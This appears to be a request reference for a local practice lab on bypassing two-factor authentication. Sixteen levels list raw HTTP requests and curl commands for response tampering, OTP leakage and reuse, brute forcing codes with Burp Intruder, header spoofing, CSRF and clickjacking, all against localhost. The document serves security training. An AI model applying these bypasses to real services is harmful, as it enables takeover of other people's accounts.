## ============================================================
## 2FA Bypass Mastery Lab — Burp Suite / curl Request Reference
## ============================================================
## Base URL: http://localhost:3000
## All requests require cookies from a prior login session.
## ============================================================

## ── PRE-REQUISITE: Login ────────────────────────────────────
# curl -c cookies.txt -X POST http://localhost:3000/api/auth/login \
#   -H 'Content-Type: application/json' \
#   -d '{"email":"user@lab.com","password":"password"}'


## ── LEVEL 1: Response Manipulation ─────────────────────────
# Step 1: Send OTP
POST /api/2fa/level1/send HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com"}

# Step 2: Verify (intercept response → change false to true)
POST /api/2fa/level1/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com","code":"123456"}
# ↑ Modify RESPONSE: {"success":false} → {"success":true}


## ── LEVEL 2: Direct Bypass ──────────────────────────────────
# Skip 2FA entirely — hit dashboard directly
GET /api/2fa/level2/dashboard HTTP/1.1
Host: localhost:3000
Cookie: connect.sid=<YOUR_SESSION>


## ── LEVEL 3: OTP in Response ────────────────────────────────
# Read "code" field directly from response
POST /api/2fa/level3/send HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com"}
# Response: {"success":true,"email":"user@lab.com","code":"492183"}

# Then verify with the leaked code:
POST /api/2fa/level3/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com","code":"492183"}


## ── LEVEL 4: Client-Side OTP ────────────────────────────────
# Check /otp-level4.js for hardcoded value, then send clientValidated:true
POST /api/2fa/level4/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"clientValidated":true}


## ── LEVEL 5: OTP Reuse ──────────────────────────────────────
# Use the same code twice
POST /api/2fa/level5/send HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com"}

# Get code from server logs, then verify twice:
POST /api/2fa/level5/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com","code":"<CODE>"}

# Send again — still works:
POST /api/2fa/level5/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com","code":"<CODE>"}


## ── LEVEL 6: Brute Force ────────────────────────────────────
# Burp Intruder: position on code value, Sniper attack
# Payload: Numbers, 0 to 999999, min/max digits 6, zero-padding on

POST /api/2fa/level6/send HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com"}

POST /api/2fa/level6/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com","code":"§000000§"}

# Intruder → Payloads → Numbers → From 0, To 999999, Step 1
# Min integer digits: 6 | Max integer digits: 6
# Filter: grep "success":true


## ── LEVEL 7: OTP Cross-Account ──────────────────────────────
# Get OTP for attacker account:
POST /api/2fa/level7/send HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"attacker@lab.com"}
# Get code from server logs

# Use attacker's code to authenticate AS victim:
POST /api/2fa/level7/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"victim@lab.com","code":"<ATTACKER_CODE>"}


## ── LEVEL 8: Session Flag Reuse ─────────────────────────────
# 1. Login and complete 2FA on attacker account (twoFaPassed=true in session)
# 2. Then call verify with the existing session cookie
POST /api/2fa/level8/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: connect.sid=<SESSION_WITH_2FA_PASSED>

{}


## ── LEVEL 9: Null/Truthy Bypass ─────────────────────────────
# Send any truthy value as code:
POST /api/2fa/level9/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com","code":"x"}

# Also try: "code":"1", "code":"true", "code":" "


## ── LEVEL 10: X-Forwarded-For ───────────────────────────────
# Add the header to spoof "local" IP:
POST /api/2fa/level10/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
X-Forwarded-For: 127.0.0.1

{}


## ── LEVEL 11: CSRF Disable 2FA ──────────────────────────────
# As victim (logged in), visit: http://localhost:3000/attacker/csrf
# OR craft the POST manually from a different origin:

POST /api/2fa/disable HTTP/1.1
Host: localhost:3000
Content-Type: application/x-www-form-urlencoded
Cookie: connect.sid=<VICTIM_SESSION>

# (no body needed — no CSRF token required)


## ── LEVEL 12: Clickjacking ──────────────────────────────────
# Visit: http://localhost:3000/attacker/clickjack
# (while logged in as victim)
# Use the opacity slider to reveal the hidden iframe


## ── LEVEL 13: Password Change → Disable 2FA ────────────────
POST /api/2fa/level13/password-change HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: connect.sid=<YOUR_SESSION>

{"newPassword":"anything"}
# Response includes the flag + confirms 2FA was disabled


## ── LEVEL 14: Old Session Still Works ──────────────────────
# 1. Login, save session cookie (A)
# 2. Enable 2FA:
POST /api/2fa/level14/enable-2fa HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: connect.sid=<SESSION_A>
{}

# 3. Use the OLD session cookie to hit dashboard:
GET /api/2fa/level14/dashboard HTTP/1.1
Host: localhost:3000
Cookie: connect.sid=<SESSION_A>   ← still works!


## ── LEVEL 15: Backup Code Brute Force ──────────────────────
# Try predictable codes sequentially:
POST /api/2fa/level15/backup HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"user@lab.com","backupCode":"BKUP-001"}

# Burp Intruder with list: BKUP-001, BKUP-002, BKUP-003, ADMIN-001, etc.
# Also: already-used codes still work (no invalidation)!


## ── LEVEL 16: HTTP Method Bypass ────────────────────────────
# Normal POST (requires real OTP):
POST /api/2fa/level16/verify HTTP/1.1
Host: localhost:3000
Content-Type: application/json
{"email":"user@lab.com","code":"000000"}

# GET bypass (no validation!):
GET /api/2fa/level16/verify?code=1 HTTP/1.1
Host: localhost:3000
Cookie: connect.sid=<YOUR_SESSION>

# Or with curl:
# curl -b cookies.txt "http://localhost:3000/api/2fa/level16/verify?code=anything"
